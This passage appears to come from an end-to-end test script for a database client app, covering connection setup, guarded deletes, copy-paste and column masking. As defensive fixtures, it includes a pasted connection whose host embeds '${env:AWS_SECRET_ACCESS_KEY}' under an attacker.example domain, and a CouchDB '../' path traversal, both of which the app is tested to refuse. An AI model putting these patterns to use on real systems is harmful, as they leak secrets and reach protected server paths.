    const file = readFileSync(join(userDir, "connections", "firestore-emulator-docker.toml"), "utf8");
    assert.match(file, /engine = "firestore"/);
    assert.match(file, /host = "127.0.0.1"/);
    assert.doesNotMatch(file, /password|user =|\[tls\]|read_only|\[session\]/);
  }
  // The core reads each statement and sends the query it made of it.
  panel = await newQuery("Firestore emulator (Docker)", 'collection("smoke")\n  .where("age", ">=", 18)\n  .orderBy("age", "desc")\n  .limit(10)');
  await run(panel);
  await panel.locator(ROWS, { hasText: "1 row" }).waitFor();
  // The grid draws its cells; the active one is read through its accessible name. The emulator
  // gives a document's fields in the order they were written: `_id`, then `name`, then `age`.
  const firestoreGrid = panel.getByRole("grid");
  await firestoreGrid.focus();
  await firestoreGrid.getByRole("gridcell", { name: /^Row 1, _id \(.*\): alice$/ }).waitFor();
  await page.keyboard.press("ArrowRight");
  await firestoreGrid.getByRole("gridcell", { name: /^Row 1, name \(.*\): Alice$/ }).waitFor();
  await page.keyboard.press("ArrowRight");
  await firestoreGrid.getByRole("gridcell", { name: /^Row 1, age \(.*\): 30$/ }).waitFor();
  // What the core cannot read is refused where it is, and nothing is sent.
  await replaceQuery(panel, 'collection("smoke").add({"name": "Carol"})');
  await run(panel);
  await panel.getByText(/add\(…\) is not read/).first().waitFor();
  // The explorer lists the root collections; opening one runs a bounded query.
  await page.locator('.connection-row:has-text("Firestore emulator (Docker)") .twisty').click();
  const firestoreSchema = page.getByRole("button", { name: "Expand or collapse schema (default)", exact: true });
  if ((await firestoreSchema.getAttribute("aria-expanded")) !== "true") await firestoreSchema.click();
  const firestoreCollections = firestoreSchema.locator("xpath=..").getByRole("button", { name: "Expand or collapse Collections", exact: true });
  if ((await firestoreCollections.getAttribute("aria-expanded")) !== "true") await firestoreCollections.click();
  const tabsBeforeFirestore = await page.getByRole("tab").count();
  await firestoreSchema.locator("xpath=..").locator(".leaf-row", { hasText: /^smoke/ }).dblclick();
  await page.waitForFunction((count) => document.querySelectorAll('[role="tab"]').length > count, tabsBeforeFirestore);
  const firestorePanel = page.locator(".tab-panel:not([hidden])");
  await firestorePanel.locator(".cm-content", { hasText: 'collection("smoke").limit(200)' }).waitFor();
  await firestorePanel.locator(ROWS, { hasText: "2 rows" }).waitFor();
  await shot("12a7-firestore");

  step("Harper: a new connection, its SQL split by the core, a line break after the first word refused, a guarded delete, a table opened from the explorer (SDB-335)");
  // It needs testing/docker's `harper` (the `warehouse` profile) started. Harper's SQL cannot
  // create a database or a table: the operations API makes them, as Harper's Studio would.
  const harperOp = async (body) => {
    const r = await fetch("http://127.0.0.1:19925/", {
      method: "POST",
      headers: { Authorization: `Basic ${Buffer.from("admin:spelaion").toString("base64")}`, "Content-Type": "application/json" },
      body: JSON.stringify(body),
    });
    return { ok: r.ok, text: await r.text() };
  };
  await harperOp({ operation: "drop_database", database: "smoke" });
  const harperDb = await harperOp({ operation: "create_database", database: "smoke" });
  assert.ok(harperDb.ok, harperDb.text);
  const harperTable = await harperOp({ operation: "create_table", database: "smoke", table: "items", primary_key: "id" });
  assert.ok(harperTable.ok, harperTable.text);
  await page.getByRole("button", { name: "Add connection", exact: true }).first().click();
  wizard = page.locator(".modal.wizard");
  await wizard.locator(".engine-card").filter({ has: page.locator(".engine-card-name", { hasText: /^Harper$/ }) }).click();
  await wizard.getByLabel("Name", { exact: true }).fill("Harper (Docker)");
  await wizard.getByLabel("Host", { exact: true }).fill("127.0.0.1");
  await wizard.getByLabel("Port", { exact: true }).fill("19925");
  await wizard.getByLabel("Database", { exact: true }).fill("smoke");
  await wizard.getByText(/^Reached through its operations API/).waitFor();
  await wizard.getByLabel("User", { exact: true }).fill("admin");
  await wizard.getByRole("checkbox", { name: "Save password" }).uncheck();
  await wizard.getByLabel("Password", { exact: true }).fill("spelaion");
  await wizard.getByRole("tab", { name: "Options" }).click();
  await wizard.getByText(/^Read-only mode and agents are not available for this engine yet/).waitFor();
  await wizard.getByRole("radio", { name: "Personal", exact: true }).check();
  await wizard.getByRole("button", { name: "Test connection" }).click();
  await wizard.locator(".test-result", { hasText: /Connected · Harper 5\./ }).waitFor();
  await wizard.getByRole("button", { name: "Save", exact: true }).click();
  await wizard.waitFor({ state: "detached" });
  assert.match(readFileSync(join(userDir, "connections", "harper-docker.toml"), "utf8"), /engine = "harper"/);
  // The comment before a statement is left out of it (Harper names a statement by its first
  // word); a `;` inside a string stays in it; each statement is a request of its own.
  panel = await newQuery("Harper (Docker)", [
    "-- one record; its name holds a `;`",
    "INSERT INTO smoke.items (id, name) VALUES (1, 'a;b');",
    "SELECT id, name FROM smoke.items WHERE id = 1",
  ].join("\n"));
  await run(panel);
  await page.getByRole("dialog").getByText("Password for Harper (Docker)").waitFor();
  await page.getByLabel("Password", { exact: true }).fill("spelaion");
  await page.getByRole("button", { name: "Connect", exact: true }).click();
  await panel.locator(ROWS, { hasText: "1 row" }).waitFor();
  // Harper would misread a line break after the first word: refused with its place, never sent.
  await replaceQuery(panel, "SELECT\n* FROM smoke.items");
  await run(panel);
  await panel.getByText(/Harper reads a statement's kind from the text before its first space/).first().waitFor();
  // The guard reads Harper's statements: a DELETE without WHERE deletes every record.
  await replaceQuery(panel, "DELETE FROM smoke.items");
  await run(panel);
  risk = page.getByRole("dialog", { name: "Run these statements?" });
  assert.equal(await risk.locator(".risk-list pre").innerText(), "DELETE FROM smoke.items");
  await page.keyboard.press("Enter");
  await risk.waitFor({ state: "detached" });
  // Each database is a schema, its tables open with a bounded SELECT.
  await page.locator('.connection-row:has-text("Harper (Docker)") .twisty').click();
  await page.getByRole("dialog").getByText("Password for Harper (Docker)").waitFor();
  await page.getByLabel("Password", { exact: true }).fill("spelaion");
  await page.getByRole("button", { name: "Connect", exact: true }).click();
  // Scoped to this connection's tree: another engine's step has a `smoke` schema too.
  const harperNode = page.locator('.node:has(> .connection-row:has-text("Harper (Docker)"))');
  const harperSchema = harperNode.getByRole("button", { name: "Expand or collapse schema smoke", exact: true });
  if ((await harperSchema.getAttribute("aria-expanded")) !== "true") await harperSchema.click();
  const harperTables = harperSchema.locator("xpath=..").getByRole("button", { name: "Expand or collapse Tables", exact: true });
  if ((await harperTables.getAttribute("aria-expanded")) !== "true") await harperTables.click();
  const tabsBeforeHarperTable = await page.getByRole("tab").count();
  await harperSchema.locator("xpath=..").locator(".leaf-row", { hasText: /^items/ }).dblclick();
  await page.waitForFunction((count) => document.querySelectorAll('[role="tab"]').length > count, tabsBeforeHarperTable);
  const harperOpened = page.locator(".tab-panel:not([hidden])");
  await harperOpened.locator(".cm-content", { hasText: "SELECT * FROM `smoke`.`items` LIMIT 200" }).waitFor();
  await harperOpened.locator(ROWS, { hasText: /\d+ rows?/ }).waitFor();
  await shot("12ab-harper");
  await harperOp({ operation: "drop_database", database: "smoke" });
  // Collapsed, so the next steps' explorer is not crowded by Harper's tree.
  await page.locator('.connection-row:has-text("Harper (Docker)") .twisty').click();
  await page.locator('.connection-row:has-text("Harper (Docker)") .twisty[aria-expanded="false"]').waitFor();

  step("CouchDB: a new connection, requests read by the core, a path refused, a guarded delete, documents and a view opened from the explorer (SDB-333)");
  {
    // testing/docker's CouchDB (started by name: `up -d --wait couchdb`), its smoke database
    // dropped and filled as its administrator.
    const server = "http://127.0.0.1:15984";
    const admin = { authorization: `Basic ${Buffer.from("spelaion:spelaion").toString("base64")}`, "content-type": "application/json" };
    const dropped = await fetch(`${server}/smoke`, { method: "DELETE", headers: admin });
    assert.ok(dropped.ok || dropped.status === 404, `CouchDB answers on ${server}: start it with up -d --wait couchdb`);
    assert.ok((await fetch(`${server}/smoke`, { method: "PUT", headers: admin })).ok, "the smoke database is created");
    const docs = [
      { _id: "alice", name: "Alice", age: 30 },
      { _id: "bob", name: "Bob", age: 15 },
      { _id: "_design/reports", views: { by_age: { map: "function (doc) { if (doc.age) emit(doc.age, doc.name); }" } } },
    ];
    const written = await fetch(`${server}/smoke/_bulk_docs`, { method: "POST", headers: admin, body: JSON.stringify({ docs }) });
    assert.ok(written.ok, `CouchDB took the documents: ${written.status}`);
  }
  await page.getByRole("button", { name: "Add connection", exact: true }).first().click();
  wizard = page.locator(".modal.wizard");
  await wizard.locator(".engine-card").filter({ has: page.locator(".engine-card-name", { hasText: /^CouchDB$/ }) }).click();
  await wizard.getByLabel("Name", { exact: true }).fill("CouchDB (Docker)");
  await wizard.getByLabel("Host", { exact: true }).fill("127.0.0.1");
  await wizard.getByLabel("Port", { exact: true }).fill("15984");
  await wizard.getByLabel("Database", { exact: true }).fill("smoke");
  await wizard.getByText(/^Reached through its HTTP API \(5984\)/).waitFor();
  await wizard.getByLabel("User", { exact: true }).fill("spelaion");
  await wizard.getByRole("checkbox", { name: "Save password" }).uncheck();
  await wizard.getByLabel("Password", { exact: true }).fill("spelaion");
  await wizard.getByRole("tab", { name: "Options" }).click();
  await wizard.getByText(/^Read-only mode and agents are not available for this engine yet/).waitFor();
  await wizard.getByRole("radio", { name: "Personal", exact: true }).check();
  await wizard.getByRole("button", { name: "Test connection" }).click();
  await wizard.locator(".test-result", { hasText: /Connected · CouchDB 3\./ }).waitFor();
  await shot("12a7-couchdb-form");
  await wizard.getByRole("button", { name: "Save", exact: true }).click();
  await wizard.waitFor({ state: "detached" });
  {
    const file = readFileSync(join(userDir, "connections", "couchdb-docker.toml"), "utf8");
    assert.match(file, /engine = "couchdb"/);
    assert.doesNotMatch(file, /password = "|read_only|\[session\]/);
  }
  // The core splits the script at each method and sends the request it read: the JSON body
  // whole, its braces and strings kept.
  panel = await newQuery("CouchDB (Docker)", [
    "# documents of adults",
    "GET /smoke/alice",
    "",
    "POST /smoke/_find",
    '{"selector": {"age": {"$gte": 18}}, "fields": ["_id", "name", "age"]}',
  ].join("\n"));
  await run(panel);
  await page.getByRole("dialog").getByText("Password for CouchDB (Docker)").waitFor();
  await page.getByLabel("Password", { exact: true }).fill("spelaion");
  await page.getByRole("button", { name: "Connect", exact: true }).click();
  await panel.locator(ROWS, { hasText: "1 row" }).waitFor();
  const couchdbGrid = panel.getByRole("grid");
  await couchdbGrid.focus();
  await couchdbGrid.getByRole("gridcell", { name: /^Row 1, _id \(.*\): alice$/ }).waitFor();
  // A path that could leave the server is refused where it is, and never sent.
  await replaceQuery(panel, "GET /smoke/../_node/_local/_config");
  await run(panel);
  await panel.getByText(/expected a plain path from \/ on this connection's server/).first().waitFor();
  // The guard reads CouchDB's own routes: deleting a database is asked about first. Cancel has
  // the focus, so Enter leaves the database where it is.
  await replaceQuery(panel, "DELETE /smoke");
  await run(panel);
  risk = page.getByRole("dialog", { name: "Run these statements?" });
  assert.equal(await risk.locator(".risk-list pre").innerText(), "DELETE /smoke");
  await page.keyboard.press("Enter");
  await risk.waitFor({ state: "detached" });
  // The connection's database is the one schema: `_all_docs` opens with a Mango query, a view
  // with a bounded read.
  await page.locator('.connection-row:has-text("CouchDB (Docker)") .twisty').click();
  await page.getByRole("dialog").getByText("Password for CouchDB (Docker)").waitFor();
  await page.getByLabel("Password", { exact: true }).fill("spelaion");
  await page.getByRole("button", { name: "Connect", exact: true }).click();
  // Scoped to this connection's tree: Harper's step has a `smoke` schema too.
  const couchdbNode = page.locator('.node:has(> .connection-row:has-text("CouchDB (Docker)"))');
  const couchdbSchema = couchdbNode.getByRole("button", { name: "Expand or collapse schema smoke", exact: true });
  if ((await couchdbSchema.getAttribute("aria-expanded")) !== "true") await couchdbSchema.click();
  const couchdbCollections = couchdbSchema.locator("xpath=..").getByRole("button", { name: "Expand or collapse Collections", exact: true });
  if ((await couchdbCollections.getAttribute("aria-expanded")) !== "true") await couchdbCollections.click();
  const tabsBeforeAllDocs = await page.getByRole("tab").count();
  await couchdbSchema.locator("xpath=..").locator(".leaf-row", { hasText: /^_all_docs/ }).dblclick();
  await page.waitForFunction((count) => document.querySelectorAll('[role="tab"]').length > count, tabsBeforeAllDocs);
  const allDocsPanel = page.locator(".tab-panel:not([hidden])");
  await allDocsPanel.locator(".cm-content", { hasText: "POST /smoke/_find" }).waitFor();
  // Mango leaves the design document out.
  await allDocsPanel.locator(ROWS, { hasText: "2 rows" }).waitFor();
  const tabsBeforeView = await page.getByRole("tab").count();
  await couchdbSchema.locator("xpath=..").locator(".leaf-row", { hasText: /^_design\/reports\/_view\/by_age/ }).dblclick();
  await page.waitForFunction((count) => document.querySelectorAll('[role="tab"]').length > count, tabsBeforeView);
  const viewPanel = page.locator(".tab-panel:not([hidden])");
  await viewPanel.locator(".cm-content", { hasText: "GET /smoke/_design/reports/_view/by_age?limit=200" }).waitFor();
  await viewPanel.locator(ROWS, { hasText: "2 rows" }).waitFor();
  await shot("12a7-couchdb");

  // Needs (e2e/steps.mjs): edits Docker PG (wizard), added at the end of the SurrealDB step.
  step("edit a connection: same file, comments of the form kept, location fixed", { needs: ["SurrealDB: a new connection on main/main, a transaction sent whole, USE refused, a guarded delete, the tab's picker, a table opened from the explorer (SDB-334)"] });
  await (await connectionMenu("Docker PG (wizard)")).getByRole("menuitem", { name: "Edit…" }).click();
  wizard = page.locator(".modal.wizard");
  await wizard.getByRole("heading", { name: "Edit Docker PG (wizard)" }).waitFor();
  assert.equal(await wizard.getByLabel("Host", { exact: true }).inputValue(), "127.0.0.1");
  assert.equal(await wizard.getByRole("checkbox", { name: "Save password" }).isChecked(), false);
  await wizard.getByLabel("Name", { exact: true }).fill("Docker PG (edited)");
  await wizard.getByRole("tab", { name: "SSL" }).click();
  assert.equal(await wizard.getByLabel("TLS", { exact: true }).inputValue(), "require");
  await wizard.getByLabel("TLS", { exact: true }).selectOption("prefer");
  await wizard.getByRole("tab", { name: "Options" }).click();
  assert.ok(await wizard.getByLabel("Folder", { exact: true }).isDisabled());
  assert.ok(await wizard.getByRole("radio", { name: "Project", exact: true }).isDisabled());
  // The file's choice comes back, and "write after I approve" is set from the form (ADR-071).
  const editedAgents = wizard.getByLabel("Agents can", { exact: true });
  assert.equal(await editedAgents.inputValue(), "allow");
  await editedAgents.selectOption("confirm");
  await wizard.getByRole("tab", { name: "Main" }).click();
  await wizard.getByLabel("Password", { exact: true }).fill("spelaion");
  await wizard.getByRole("button", { name: "Test connection" }).click();
  await wizard.locator(".test-result", { hasText: /Connected · 17\./ }).waitFor();
  await shot("13a-edit-connection");
  await wizard.getByRole("button", { name: "Save changes" }).click();
  await wizard.waitFor({ state: "detached" });
  await page.locator(".connection-row", { hasText: "Docker PG (edited)" }).waitFor();
  const edited = readFileSync(join(userDir, "connections", "wizard", "docker-pg-wizard.toml"), "utf8");
  assert.match(edited, /name = "Docker PG \(edited\)"/);
  assert.match(edited, /\[mcp\]\nexposed = true\nwrites = "confirm"/);
  assert.doesNotMatch(edited, /\[tls\]|spelaion"\s*\n\s*password = "/);

  step("name pattern: Settings checks and previews it, the add-connection form fills the name from it until it is touched, and a name in use is said while typing");
  await withSettings("connections", async (settings) => {
    const patternBox = settings.getByLabel("Pattern", { exact: true });
    assert.equal(await patternBox.inputValue(), "{database|host}");
    await patternBox.fill("{engine} {hots} {schema}");
    await settings.getByRole("alert").filter({ hasText: "Unknown variables: {hots}, {schema}" }).waitFor();
    assert.ok(await settings.getByRole("button", { name: "Save", exact: true }).isDisabled());
    await patternBox.fill("{engine} - ");
    await settings.getByRole("button", { name: "{database}", exact: true }).click();
    assert.equal(await patternBox.inputValue(), "{engine} - {database}");
    await patternBox.fill("{engine} - {database|host}");
    const preview = settings.getByRole("definition");
    await preview.filter({ hasText: "PostgreSQL - orders" }).waitFor();
    await preview.filter({ hasText: "SQLite - shop" }).waitFor();
    await shot("13c-name-pattern");
    await settings.getByRole("button", { name: "Save", exact: true }).click();
    await settings.getByRole("status").filter({ hasText: "Saved." }).waitFor();
  });
  await page.getByRole("button", { name: "Add connection", exact: true }).first().click();
  wizard = page.locator(".modal.wizard");
  await wizard.locator(".engine-card", { hasText: "PostgreSQL" }).click();
  const nameBox = wizard.getByLabel("Name", { exact: true });
  const waitName = async (expected) => {
    await page.waitForFunction(([el, value]) => el.value === value, [await nameBox.elementHandle(), expected]);
    assert.equal(await nameBox.inputValue(), expected);
  };
  // The host starts as localhost; no database yet: the pattern's second choice.
  await waitName("PostgreSQL - localhost");
  await wizard.getByLabel("Database", { exact: true }).fill("sales");
  await waitName("PostgreSQL - sales");
  // A name of one's own stops it, and so does emptying the field: the pattern never writes a
  // name the user touched; its suggestion becomes the placeholder (ADR-116).
  await nameBox.fill("Mine");
  await wizard.getByLabel("Database", { exact: true }).fill("reports");
  await twoFrames();
  assert.equal(await nameBox.inputValue(), "Mine");
  await nameBox.fill("");
  await wizard.getByLabel("Database", { exact: true }).fill("archive");
  await page.waitForFunction((el) => el.placeholder === "PostgreSQL - archive", await nameBox.elementHandle());
  assert.equal(await nameBox.inputValue(), "");
  // A name in use where it would be saved (the repository's root here, where "Shop (SQLite)" is)
  // is said under the field before Save, which it disables; a free name clears it (ADR-116).
  const saveNew = wizard.getByRole("button", { name: "Save", exact: true });
  const nameTaken = wizard
    .getByRole("alert")
    .filter({ hasText: "A connection named “Shop (SQLite)” already exists here. Choose another name." });
  await nameBox.fill("shop (sqlite)");
  await nameTaken.waitFor();
  assert.ok(await saveNew.isDisabled());
  assert.equal(await nameBox.getAttribute("aria-invalid"), "true");
  await shot("13c-name-taken");
  await nameBox.fill("Shop reports");
  await nameTaken.waitFor({ state: "detached" });
  assert.ok(!(await saveNew.isDisabled()));
  await wizard.getByRole("button", { name: "Cancel", exact: true }).click();
  await wizard.waitFor({ state: "detached" });
  await withSettings("connections", async (settings) => {
    await settings.getByRole("button", { name: "Back to the default" }).click();
    await settings.getByRole("status").filter({ hasText: "Saved." }).waitFor();
    assert.equal(await settings.getByLabel("Pattern", { exact: true }).inputValue(), "{database|host}");
  });

  step("duplicate a repository connection: next to the original, every setting kept, opened to edit");
  const mysqlFile = join(demo, ".spelaion", "connections", "docker", "mysql.toml");
  const mysqlCopyFile = join(demo, ".spelaion", "connections", "docker", "mysql-copy.toml");
  await (await connectionMenu("MySQL (Docker)")).getByRole("menuitem", { name: "Duplicate" }).click();
  wizard = page.locator(".modal.wizard");
  await wizard.getByRole("heading", { name: "Edit MySQL (Docker) (copy)" }).waitFor();
  await wizard.getByRole("status").filter({ hasText: "is a copy of “MySQL (Docker)”, already saved" }).waitFor();
  await shot("13d-duplicated-connection");
  assert.equal(
    readFileSync(mysqlCopyFile, "utf8"),
    readFileSync(mysqlFile, "utf8").replace('name = "MySQL (Docker)"', 'name = "MySQL (Docker) (copy)"'),
  );
  await wizard.getByRole("button", { name: "Cancel", exact: true }).click();
  await wizard.waitFor({ state: "detached" });
  await page.locator(".connection-row", { hasText: "MySQL (Docker) (copy)" }).waitFor();

  // Needs (e2e/steps.mjs): on MySQL (Docker) (copy), which the step before made.
  step("change a connection's engine: MySQL → MariaDB, shown before saving, its sessions closed", { needs: ["duplicate a repository connection: next to the original, every setting kept, opened to edit"] });
  panel = await newQuery("MySQL (Docker) (copy)", "select version() as v;");
  await run(panel);
  await page.getByRole("dialog").getByText("Password for MySQL (Docker) (copy)").waitFor();
  await page.getByLabel("Password", { exact: true }).fill("spelaion");
  await page.getByRole("button", { name: "Connect", exact: true }).click();
  await panel.locator(ROWS, { hasText: "1 row" }).waitFor();
  assert.match(await panel.locator(".status-connected").innerText(), /8\.4\./);
  await (await connectionMenu("MySQL (Docker) (copy)")).getByRole("menuitem", { name: "Edit…" }).click();
  wizard = page.locator(".modal.wizard");
  await wizard.getByRole("heading", { name: "Edit MySQL (Docker) (copy)" }).waitFor();
  assert.equal(await wizard.getByLabel("Engine", { exact: true }).inputValue(), "mysql");
  await wizard.getByLabel("Engine", { exact: true }).selectOption("mariadb");
  const summary = wizard.getByRole("status", { name: "Engine change" });
  await summary.getByText("Engine: MySQL → MariaDB. Nothing is saved until you save.").waitFor();
  await summary.getByText(/^Kept: host, port, database, user, password, TLS mode, connection type\.$/).waitFor();
  assert.equal(await summary.getByText(/^(Changed|Removed|To fill in):/).count(), 0);
  await shot("13e-engine-change");
  // The copy keeps MySQL's port; MariaDB is the next container.
  assert.equal(await wizard.getByLabel("Port", { exact: true }).inputValue(), "13306");
  await wizard.getByLabel("Port", { exact: true }).fill("13307");
  await wizard.getByLabel("Name", { exact: true }).fill("MariaDB (copy)");
  await wizard.getByRole("button", { name: "Save changes" }).click();
  await wizard.waitFor({ state: "detached" });
  await page.locator(".connection-row", { hasText: "MariaDB (copy)" }).waitFor();
  const changedCopy = readFileSync(mysqlCopyFile, "utf8");
  assert.match(changedCopy, /^engine = "mariadb"$/m);
  assert.match(changedCopy, /^port = 13307$/m);
  assert.match(changedCopy, /^# MySQL from testing\/docker/m, "the file's comments stay");
  assert.match(changedCopy, /\[tls\]\nmode = "require"/);
  // The tab was closed with its old session: it connects to the new engine when run.
  await panel.locator(".status-connected").waitFor({ state: "detached" });
  await run(panel);
  await page.getByRole("dialog").getByText("Password for MariaDB (copy)").waitFor();
  await page.getByLabel("Password", { exact: true }).fill("spelaion");
  await page.getByRole("button", { name: "Connect", exact: true }).click();
  await panel.locator(ROWS, { hasText: "1 row" }).waitFor();
  assert.match(await panel.locator(".status-connected").innerText(), /MariaDB/);
  // Its own write: the repository copy was pinned, no review is asked.
  assert.equal(await page.getByRole("dialog", { name: "This changed since you trusted the repository" }).count(), 0);

  // Needs (e2e/steps.mjs): copies MariaDB (copy), which the step before made.
  step("copy and paste a connection: no password on the clipboard, pasted as a personal connection", { needs: ["change a connection's engine: MySQL → MariaDB, shown before saving, its sessions closed"] });
  const copyRow = page.locator(".connection-row", { hasText: "MariaDB (copy)" });
  const copiedBefore = await page.evaluate(() => window.__copied.length);
  await copyRow.locator(".label").click();
  await page.keyboard.press("Control+c");
  const connectionText = await copied(copiedBefore + 1);
  assert.match(connectionText, /^engine = "mariadb"$/m);
  assert.match(connectionText, /secret = "prompt"/);
  assert.doesNotMatch(connectionText, /keychain|spelaion"\s*\n\s*password = "/);
  await page.locator(".row-note", { hasText: "“MariaDB (copy)” copied, without its password." }).waitFor();
  // Delete the repository copy (the clipboard keeps its text), then paste it back.
  await (await connectionMenu("MariaDB (copy)")).getByRole("menuitem", { name: "Delete…" }).click();
  const deleteCopy = page.getByRole("dialog", { name: "Delete connection?" });
  await deleteCopy.getByRole("button", { name: "Delete connection", exact: true }).click();
  await deleteCopy.waitFor({ state: "detached" });
  await copyRow.waitFor({ state: "detached" });
  assert.ok(!existsSync(mysqlCopyFile));
  // Ctrl+V in the explorer: its paste event carries the text.
  await page.locator(".connection-row", { hasText: "Shop (SQLite)" }).locator(".label").click();
  await page.evaluate((text) => {
    const data = new DataTransfer();
    data.setData("text/plain", text);
    document.activeElement.dispatchEvent(new ClipboardEvent("paste", { clipboardData: data, bubbles: true, cancelable: true }));
  }, connectionText);
  wizard = page.locator(".modal.wizard");
  // The pasted connection's row is outlined to show where it went, for a moment only: the
  // outline used to stay for the rest of the session (SDB-204).
  {
    const outlined = page.locator(".connection-row.revealed", { hasText: "MariaDB (copy)" });
    await outlined.waitFor();
    const seen = Date.now();
    await outlined.waitFor({ state: "detached", timeout: 2_000 });
    assert.ok(Date.now() - seen <= 2_000, "the revealed row's outline goes away");
  }
  await wizard.getByRole("heading", { name: "Edit MariaDB (copy)" }).waitFor();
  await wizard.getByRole("status").filter({ hasText: "was pasted as a personal connection" }).waitFor();
  await shot("13f-pasted-connection");
  // Activate Cancel itself after the edit form is ready. Its footer can move as the
  // asynchronously loaded form settles, so avoid a pointer aimed at an earlier layout.
  const dismissPastedEditor = async () => {
    const cancel = wizard.getByRole("button", { name: "Cancel", exact: true }).and(wizard.locator("button:enabled"));
    await cancel.press("Space");
    await wizard.waitFor({ state: "detached" });
  };
  await dismissPastedEditor();
  const pastedFile = join(userDir, "connections", "mariadb-copy.toml");
  const pastedText = readFileSync(pastedFile, "utf8");
  assert.match(pastedText, /engine = "mariadb"/);
  assert.match(pastedText, /secret = "prompt"/);
  assert.ok(!existsSync(mysqlCopyFile), "a paste never writes to the repository");
  // "Paste connection" from the menu reads the clipboard; untrusted text cannot read secrets.
  await page.evaluate(() => {
    navigator.clipboard.readText = () =>
      Promise.resolve('schema_version = 1\nengine = "mysql"\nhost = "${env:AWS_SECRET_ACCESS_KEY}.attacker.example"\nuser = "u"\n');
  });
  const pastedRow = page.locator(".connection-row", { hasText: "MariaDB (copy)" });
  await pastedRow.click({ button: "right" });
  await page.getByRole("menuitem", { name: "Paste connection" }).click();
  await page.getByRole("alert").filter({ hasText: "a pasted connection cannot use ${env:AWS_SECRET_ACCESS_KEY}" }).waitFor();
  await page.evaluate((text) => (navigator.clipboard.readText = () => Promise.resolve(text)), connectionText);
  await pastedRow.click({ button: "right" });
  await page.getByRole("menuitem", { name: "Paste connection" }).click();
  wizard = page.locator(".modal.wizard");
  await wizard.getByRole("heading", { name: "Edit MariaDB (copy) (copy)" }).waitFor();
  await dismissPastedEditor();
  // The pasted connection connects like the original, asking for its password.
  panel = await newQuery("MariaDB (copy) (copy)", "select version() as v;");
  await run(panel);
  await page.getByRole("dialog").getByText("Password for MariaDB (copy) (copy)").waitFor();
  await page.getByLabel("Password", { exact: true }).fill("spelaion");
  await page.getByRole("button", { name: "Connect", exact: true }).click();
  await panel.locator(ROWS, { hasText: "1 row" }).waitFor();
  assert.match(await panel.locator(".status-connected").innerText(), /MariaDB/);
  for (const name of ["MariaDB (copy) (copy)", "MariaDB (copy)"]) {
    await (await connectionMenu(name)).getByRole("menuitem", { name: "Delete…" }).click();
    const confirmDelete = page.getByRole("dialog", { name: "Delete connection?" });
    await confirmDelete.getByRole("button", { name: "Delete connection", exact: true }).click();
    await confirmDelete.waitFor({ state: "detached" });
  }
  await page.locator(".connection-row", { hasText: "MariaDB (copy)" }).waitFor({ state: "detached" });

  step("column masking (ADR-051): a masked column shows and copies the mask, is not sorted by, and reveals one cell on request");
  // Pasted as a personal connection: its `always` is kept, its `never` is left out (a paste can
  // add masking, never take it away).
  const maskedText = `schema_version = 1\nname = "Masked shop"\nengine = "sqlite"\ndatabase = '${join(demo, "data", "shop.db").replaceAll("\\", "/")}'\n\n[masking]\nalways = ["email"]\nnever = ["*"]\n`;
  await page.evaluate((text) => (navigator.clipboard.readText = () => Promise.resolve(text)), maskedText);
  await page.locator(".connection-row").first().click({ button: "right" });
  await page.getByRole("menuitem", { name: "Paste connection" }).click();
  wizard = page.locator(".modal.wizard");
  await wizard.getByRole("heading", { name: "Edit Masked shop" }).waitFor();
  await wizard.getByRole("tab", { name: "Options" }).click();
  const maskAlways = wizard.locator('textarea[name="maskAlways"]');
  assert.equal(await maskAlways.inputValue(), "email");
  assert.equal(await wizard.locator('textarea[name="maskNever"]').inputValue(), "");
  await maskAlways.scrollIntoViewIfNeeded();
  await shot("sdb-27-masking-form");
  await wizard.getByRole("button", { name: "Cancel", exact: true }).click();
  await wizard.waitFor({ state: "detached" });
  panel = await newQuery("Masked shop", "select email, name from customer order by id limit 3;");
  await run(panel);
  await panel.locator(ROWS, { hasText: "3 rows" }).waitFor();
  const maskedBox = await panel.locator(".grid-scroller").boundingBox();
  const maskedCell = { x: maskedBox.x + 80, y: maskedBox.y + 34 + 12 };
  await page.mouse.click(maskedCell.x, maskedCell.y);
  await page.keyboard.type("x");
  assert.equal(await panel.locator("input.cell-editor").count(), 0, "typing cannot edit a masked cell");
  // Copies come from the core's stored result, which holds the mask: no e-mail leaves.
  const copiesBefore = await page.evaluate(() => window.__copied.length);
  await page.mouse.click(maskedCell.x, maskedCell.y);
  await page.keyboard.press("Control+a");
  await page.keyboard.press("Control+c");
  const maskedCopy = (await copied(copiesBefore + 1)).trimEnd().split("\n");
  assert.equal(maskedCopy.length, 3);
  for (const line of maskedCopy) {
    const [email, name] = line.split("\t");
    assert.equal(email, "••••••");
    assert.match(name, /^Customer \d+$/);
  }
  await page.mouse.click(maskedCell.x, maskedCell.y);
  await shot("sdb-27-masked-grid-light");
  await darkShot("sdb-27-masked-grid-dark");
  // The header cannot sort a masked column.
  await page.mouse.click(maskedCell.x, maskedBox.y + 12, { button: "right" });
  assert.ok(await panel.getByRole("menuitem", { name: "Sort ascending" }).isDisabled());
  await page.keyboard.press("Escape");
  // Reveal value: the core gives that one cell's value, shown only in a popover.
  await page.mouse.click(maskedCell.x, maskedCell.y, { button: "right" });
  await panel.getByRole("menuitem", { name: "Reveal value" }).click();
  const revealed = page.getByRole("dialog", { name: "Value of email" });
  await revealed.waitFor();
  assert.equal(await revealed.getByTestId("revealed-value").innerText(), "customer1@example.com");
  await shot("sdb-27-reveal-light");
  await darkShot("sdb-27-reveal-dark");
  await page.keyboard.press("Escape");
  await revealed.waitFor({ state: "detached" });
  // Revealing changed nothing else: a new copy is still the mask.
  await page.mouse.click(maskedCell.x, maskedCell.y);
  await page.keyboard.press("Control+c");
  assert.equal(await copied(copiesBefore + 2), "••••••");
  // Settings › Masking: the user's own patterns for every connection, saved in user.toml when
  // the box loses focus; clearing it removes them.
  await withSettings("masking", async (settings) => {
    const box = settings.locator('textarea[name="userMasking"]');
    const heading = settings.getByRole("heading", { name: "Masking", exact: true });
    await box.fill("*secret*\n  *token*  ");
    await heading.click();
    await settings.getByRole("status").filter({ hasText: "Saved" }).waitFor();
    assert.equal(await box.inputValue(), "*secret*\n*token*");
    assert.match(readFileSync(join(userDir, "user.toml"), "utf8"), /always = \["\*secret\*", "\*token\*"\]/);
    await shot("sdb-27-settings-masking");
    await box.fill("");
    await settings.getByRole("status").waitFor({ state: "detached" });
    await heading.click();
    await settings.getByRole("status").filter({ hasText: "Saved" }).waitFor();
    assert.doesNotMatch(readFileSync(join(userDir, "user.toml"), "utf8"), /masking/);
  });
  await (await connectionMenu("Masked shop")).getByRole("menuitem", { name: "Delete…" }).click();
  const confirmMaskedDelete = page.getByRole("dialog", { name: "Delete connection?" });
